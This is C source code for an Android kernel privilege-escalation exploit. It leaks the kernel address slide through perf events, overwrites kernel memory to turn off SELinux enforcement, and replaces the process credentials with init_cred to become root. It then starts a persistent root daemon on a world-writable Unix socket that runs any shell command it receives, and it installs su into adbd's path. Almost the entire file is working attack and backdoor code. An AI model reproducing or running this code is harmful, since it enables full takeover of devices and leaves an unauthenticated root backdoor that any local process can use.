// root198 v5: in-process root daemon (no exec), parent parked.
#include "common.h"
#include "kprobe_leak.h"

#include <fcntl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/un.h>
#include <sys/utsname.h>
#include <sys/wait.h>

#define SOCK_PATH "/data/local/tmp/.root.sock"

static void log_env(void)
{
    char buf[256];
    int fd;
    ssize_t n;

    {
        struct utsname u;
        if (uname(&u) == 0)
            printf("[env] kernel=%s machine=%s uid=%d euid=%d\n",
                   u.release, u.machine, getuid(), geteuid());
    }
    fd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY);
    if (fd >= 0) {
        n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n > 0) { buf[n] = 0; printf("[env] perf_event_paranoid=%s", buf); }
    }
    fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd >= 0) {
        n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n > 0) { buf[n] = 0; printf("[env] selinux_enforce=%s", buf); }
    }
}

static void log_open(void)
{
    int fd = open("/data/local/tmp/r209k.log",
                  O_WRONLY | O_CREAT | O_TRUNC | O_SYNC, 0666);
    if (fd >= 0) {
        dup2(fd, 1);
        dup2(fd, 2);
        if (fd > 2) close(fd);
    }
}


static void dump_zp(const char *tag)
{
    unsigned char *p = (unsigned char *)mmap(NULL, 4096, PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) { printf("ZP %s mmap-fail errno=%d\n", tag, errno); return; }
    printf("ZP %s:", tag);
    for (int i = 0; i < 4096; i++)
        if (p[i]) printf(" %03x=%02x", i, p[i]);
    printf("\n");
    munmap(p, 4096);
}

static void serve_root(void)
{
    int s, c;
    struct sockaddr_un a;

    signal(SIGCHLD, SIG_IGN);

    unlink(SOCK_PATH);
    s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) { perror("socket"); _exit(1); }

    memset(&a, 0, sizeof a);
    a.sun_family = AF_UNIX;
    snprintf(a.sun_path, sizeof a.sun_path, "%s", SOCK_PATH);
    if (bind(s, (struct sockaddr *)&a, sizeof a) != 0) { perror("bind"); _exit(2); }
    chmod(SOCK_PATH, 0777);
    if (listen(s, 8) != 0) { perror("listen"); _exit(3); }

    /* install su into adbd's PATH before serving */
    {
        pid_t ip = fork();
        if (ip == 0) {
            execl("/data/local/tmp/ns_install", "ns_install", (char *)NULL);
            _exit(1);
        }
        if (ip > 0) { int st; waitpid(ip, &st, 0); }
    }

    {
        int dbg = open("/data/local/tmp/rootd_dbg.log",
                       O_WRONLY | O_CREAT | O_APPEND | O_SYNC, 0666);
        if (dbg < 0) dbg = 2;
        dprintf(dbg, "serving pid=%d\n", getpid());
    }

    for (;;) {
        char cmd[8192];
        ssize_t n;
        pid_t p;

        c = accept(s, NULL, NULL);
        if (c < 0) {
            if (errno == EINTR) continue;
            perror("accept");
            _exit(4);
        }
        n = read(c, cmd, sizeof(cmd) - 1);
        {
            int dbg = open("/data/local/tmp/rootd_dbg.log",
                           O_WRONLY | O_CREAT | O_APPEND | O_SYNC, 0666);
            if (dbg >= 0) { dprintf(dbg, "accept=%d read=%zd\n", c, n); close(dbg); }
        }
        if (n <= 0) { close(c); continue; }
        cmd[n] = 0;
        {
            char *nl = strchr(cmd, '\n');
            if (nl) *nl = 0;
        }
        p = fork();
        if (p == 0) {
            dup2(c, 0); dup2(c, 1); dup2(c, 2);
            execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
            {
                int dbg = open("/data/local/tmp/rootd_dbg.log",
                               O_WRONLY | O_CREAT | O_APPEND | O_SYNC, 0666);
                if (dbg >= 0) { dprintf(dbg, "exec errno=%d\n", errno); close(dbg); }
            }
            _exit(127);
        }
        {
            int dbg = open("/data/local/tmp/rootd_dbg.log",
                           O_WRONLY | O_CREAT | O_APPEND | O_SYNC, 0666);
            if (dbg >= 0) { dprintf(dbg, "fork=%d errno=%d\n", p, errno); close(dbg); }
        }
        close(c);
        /* do not wait: a slow/hung command must not block other clients */
        (void)p;
    }
}

static void apply_slide(const struct gl_offsets *off, uint64_t slide)
{
    g_kimage_slide = slide;
    g_use_virtual = 1;
    g_scratch_lo = gl_alias_of_image(off->sym_init_task);
    g_init_area = g_scratch_lo;
    g_fake_lock = gl_alias_of_image(off->sym_panic_buf) +
                  gl_fake_lock_region_offset();
    /* 209: use __log_buf 64K aligned address (byte2=0x9b odd keeps
     * selinux_state initialized bit = 1) on the real image mapping */
    g_selinux_value = gl_alias_of_image(0xffffffc00a9b0000ULL);
}

static int try_tp_slide(const struct gl_offsets *off, uint64_t *slide, const char *tag)
{
    struct gl_perf_ctx perf;
    int rc;

    printf("[*] %s: tracepoint perf open\n", tag);
    errno = 0;
    if (gl_perf_open(&perf, off, (pid_t)gl_get_tid()) != 0) {
        printf("[-] %s: tracepoint perf open failed errno=%d (%s)\n",
               tag, errno, strerror(errno));
        return -1;
    }
    errno = 0;
    rc = gl_leak_slide(&perf, slide);
    if (rc != 0) {
        printf("[-] %s: tracepoint slide leak failed errno=%d (%s)\n",
               tag, errno, strerror(errno));
    }
    gl_perf_close(&perf);
    return rc;
}

int main(void)
{
    const struct gl_offsets *off = gl_profile();
    struct gl_perf_ctx brk;
    uint64_t slide = 0;
    const struct gl_runtime_ids *ids;
    uint64_t init_cred;
    pid_t child;
    int rc, got = 0, attempt;

    log_open();
    setvbuf(stdout, NULL, _IONBF, 0);
    log_env();

    if (!off) { puts("no profile"); return 1; }

    g_scratch_lo = gl_alias_of_image(off->sym_init_task);
    g_init_area = gl_alias_of_image(off->sym_init_task);
    g_fake_lock = gl_alias_of_image(off->sym_panic_buf) +
                  gl_fake_lock_region_offset();

    printf("[*] scratch=%#llx fake_lock=%#llx pid=%d region=%llu\n",
           (unsigned long long)g_scratch_lo,
           (unsigned long long)g_fake_lock, getpid(),
           (unsigned long long)(getpid() % 15));

    printf("[*] step trigger\n");
    if (gl_trigger_run() != 0) { puts("[-] trigger failed"); return 2; }
    puts("[+] trigger ok"); dump_zp("after-trigger");

    /* 1) non-destructive tracepoint slide leak while still enforcing */
    puts("[*] step slide leak (tracepoint, pre-selinux)");
    if (try_tp_slide(off, &slide, "pre-selinux") == 0) {
        got = 1;
        printf("[+] tracepoint slide=%#llx\n", (unsigned long long)slide);
        apply_slide(off, slide);
    }

    /* 2) selinux write: virtual alias if slide known, else linear alias
     *    (linear alias is the proven pearl 5.10.209 route, same kernel) */
    printf("[*] step selinux write (%s)\n", got ? "virtual" : "linear");
    if (gl_selinux_route(off) != 0) { puts("[-] selinux write failed"); return 3; }
    puts("[+] selinux enforcing=0"); dump_zp("after-selinux");

    /* 3) retry slide leak now that SELinux is permissive */
    if (!got) {
        puts("[*] step slide leak (tracepoint, post-selinux)");
        if (try_tp_slide(off, &slide, "post-selinux") == 0) {
            got = 1;
            printf("[+] tracepoint slide=%#llx\n", (unsigned long long)slide);
            apply_slide(off, slide);
        }
    }

    /* 4) hardware SAMPLE_IP fallback */
    if (!got) {
        printf("[*] step hw slide leak\n");
        for (attempt = 1; attempt <= 4; attempt++) {
            errno = 0;
            printf("[*] slide leak attempt %d/4\n", attempt);
            if (gl_leak_slide_ip(off, &slide) == 0) { got = 1; break; }
            printf("[-] attempt %d failed errno=%d (%s)\n",
                   attempt, errno, strerror(errno));
        }
        if (got) {
            printf("[+] slide=%#llx\n", (unsigned long long)slide);
            apply_slide(off, slide);
        }
    }

    if (!got) { puts("[-] slide leak failed (tracepoint + hw both failed)"); return 5; }

    printf("[*] step task leak\n");
    if (gl_leak_task(&brk, g_kimage_slide) != 0) { puts("[-] task leak failed"); return 6; }
    ids = gl_runtime_ids();
    if (!ids || !ids->valid) { puts("[-] no task"); return 7; }
    printf("[+] task=%#llx\n", (unsigned long long)ids->task);

    init_cred = gl_alias_of_image(off->sym_init_cred);

    printf("[*] step write cred\n");
    rc = gl_write8(ids->task + off->task_off_cred, init_cred);
    printf("[*] cred rc=%d errno=%d euid=%d\n", rc, errno, geteuid());
    if (rc != 0) { puts("[-] cred write failed"); return 8; }
    dump_zp("after-cred");

    printf("[*] step write real_cred\n");
    rc = gl_write8(ids->task + off->task_off_real_cred, init_cred);
    printf("[*] real_cred rc=%d errno=%d uid=%d\n", rc, errno, getuid());
    if (rc != 0) { puts("[-] real_cred write failed"); return 9; }
    dump_zp("after-realcred");

    printf("[*] step repair empty_zero_page[0]\n");
    rc = gl_write8(gl_alias_of_image(off->sym_zero_page), 0);
    printf("[*] repair rc=%d errno=%d\n", rc, errno);
    dump_zp("after-repair");

    setresuid(0, 0, 0);
    setresgid(0, 0, 0);
    printf("[+] root uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());

    printf("[*] step drain pi cycle\n");
    {
        int dr = gl_drain_pi_cycle();
        printf("[*] drain=%d errno=%d\n", dr, errno);
        if (dr != 0) {
            puts("[*] drain failed: park (no server)");
            for (;;) pause();
        }
    }

    printf("[*] step fork server\n");
    child = fork();
    if (child == 0) {
        serve_root();
        _exit(1);
    }
    printf("[+] server pid=%d (supervised)\n", child);
    for (;;) {
        int st;
        pid_t r;
        sleep(3);
        r = waitpid(child, &st, WNOHANG);
        if (r == child || (r < 0 && errno == ECHILD)) {
            child = fork();
            if (child == 0) {
                serve_root();
                _exit(1);
            }
            printf("[*] respawned rootd pid=%d\n", child);
        }
    }
}
